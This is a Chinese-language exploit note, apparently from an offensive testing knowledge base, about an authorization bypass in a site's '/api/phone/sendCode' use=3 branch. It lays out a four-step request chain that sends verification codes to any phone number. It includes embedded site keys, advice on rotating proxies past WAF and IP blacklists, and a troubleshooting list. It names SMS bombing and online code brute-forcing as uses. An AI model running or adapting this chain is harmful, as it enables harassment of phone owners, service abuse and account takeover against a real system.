# jpvsgc 系 /api/phone/sendCode use=3 分支鉴权降级 → 任意手机号发码

## 0. 一句话
`/api/phone/sendCode` 的 `use=3` 分支曾被判"需 clubToken（否则 GW_890401 会员访问凭证为空）"。
**本轮推翻**：只要"匿名 webToken + 试玩号登录态 + header loginName"齐全，服务端就放行，
`body.loginName` 即被当作身份，未校验目标手机号是否属于该账号 → 可对任意手机号下发验证码。

## 1. 前置条件
1. 一条能过基线的出口：`GET https://www.<host>/api/` 回 HTTP 404 / 79B / `{"path":"/"}`。
   本环境用固定代理出口 `http://<proxy>:3128`（非 JP/SG），UA 全程固定。
   注意 EdgePlus/WAF 对源 IP 敏感：GW_805021=IP 黑名单、GW_899998=WAF 拦截、rc=56/97=代理不可用 → 换出口。
2. 站点常量（换站需从该站 pc.html/前端 bundle 重抠）：`productId=PcTfdNK4EdJvxLpbvoV8Kn2798OrtxE2`、`AppId`、`v=1.0.0`、`domainName=www.<host>`、body AES key=iv=`pJK8xVrtLrBHhW4r`。
3. 前端 RSA 公钥（用于 <REDACTED> 加密密码与手机号；从 pc.html 内嵌 JS 抠，同站固定）。

签名 / 加密算法、webToken 获取、createTryAccount 建号细节**直接复用 kb#586**（`jp.build/jp.unwrap`），不要重写。

## 2. 请求链路（4 步，全部带全签名头 + Origin/Referer https://www.<host>/pc.html）
```
# 1) 匿名票据（sign2 key 用 WEB-V2-ANON）
POST /api/webToken body={"productId":"PcTfdNK4EdJvxLpbvoV8Kn2798OrtxE2"}
→ 0000；DEC.info 再 base64 解一次 = {deviceId,u2token,token}

# 2) 匿名开试玩号（captcha/captchaId 给 null）
POST /api/customer/createTryAccount body={"captcha":null,"captchaId":null,"productId":"..."}
→ 0000；DEC = {"loginName":"a02gt1052709","password":"000555", ...}

# 3) 用试玩号登录 + header loginName
POST /api/customer/login
   header: loginName: a02gt1052709
   body:   {"productId":"...","loginName":"a02gt1052709","password":"<<REDACTED>(000555)>"}
→ head.errCode=0000

# 4) ★ 发码（use=3）—— 目标手机号随意填，不必属于该账号
POST /api/phone/sendCode
   header: loginName: a02gt1052709   + 全签名头
   body:   {"productId":"PcTfdNK4EdJvxLpbvoV8Kn2798OrtxE2",
            "loginName":"a02gt1052709",
            "use":3,
            "mobileNo":"<<REDACTED>('13800138000')>",
            "phonePrefix":"0086"}
→ {"head":{"errCode":"0000","errMsg":"操作成功"},
   "body":{"messageId":"e3521e16665140b0a0edaff9f1f7b834","expire":300,
           "mobileNo":"138********","loginName":"a02gt1052709",
           "serialNum":"715","phonePrefix":"0086"}}
```

## 3. 判据
- **成立**：`head.errCode=0000` 且 `body` 同时出现 `messageId` + `expire=300` + `serialNum`，
  并且 `body.loginName` 回显的是**我自己**的试玩号（证明身份取自 body/header 的 loginName，而非 clubToken），
  `body.mobileNo` 是打码后的目标手机号 → 服务端已受理对目标号发码。
- **升级判据（未坐实，待补）**：把该 messageId 交给 `/api/phone/verifySmsCode` 校验逻辑在线试码。
  本轮 verifySmsCode 交叉测试因上下文超时未取到结果，**验证码猜中链路未坐实**，不要写成已打通。
- **不成立 / 换出口**：`GW_890401`=会员访问凭证为空（token/header loginName 没带或失效，或该站此分支确实仍硬校验 clubToken）、`GW_899998`/`GW_805021`=WAF/IP 黑名单、`GW_800301`=手机号不能为空（账号无绑号的旧形态）、rc=56/97=代理挂了。

## 4. 价值与关联
- 这是 kb#586 §4 所述"以 body.loginName 声明身份"弱校验面在**短信通道**上的延伸：
  **任意手机号可被发码**（可做短信轰炸 / 时序 oracle）。
- 结合 `/phone/verifySmsCode` 在匿名态可直达校验逻辑（同靶 finding#61）与无频控（finding#2145），
  理论上构成"对发送到任意手机号的验证码可在线暴力试码"的前置通道。
- 注意与 **kb#600（负面对照）区分**：email 通道 `sendCodeByLoginName use=8` 虽也返回 messageId，
  但假址投递失败被服务端回滚，verifySmsCode 恒 GW_800204。phone use=3 是另一分支，别混用 use 号。

## 5. 失败常见原因
1. 未带 header `loginName`（或与 body.loginName 不一致）→ 直接 GW_890401。
2. mobileNo 未 RSA 加密（传明文）→ 服务端解密失败，返回参数错误。
3. 出口被 WAF / IP 黑名单 → GW_899998 / GW_805021，换出口重来。
4. qid/t 复用（非每次现算）→ 签名失败；Sign/sign2 每次请求都要现算。
5. 同站迁移时 productId/AppId/AES key 未从新站重抠 → 签名/解密错乱。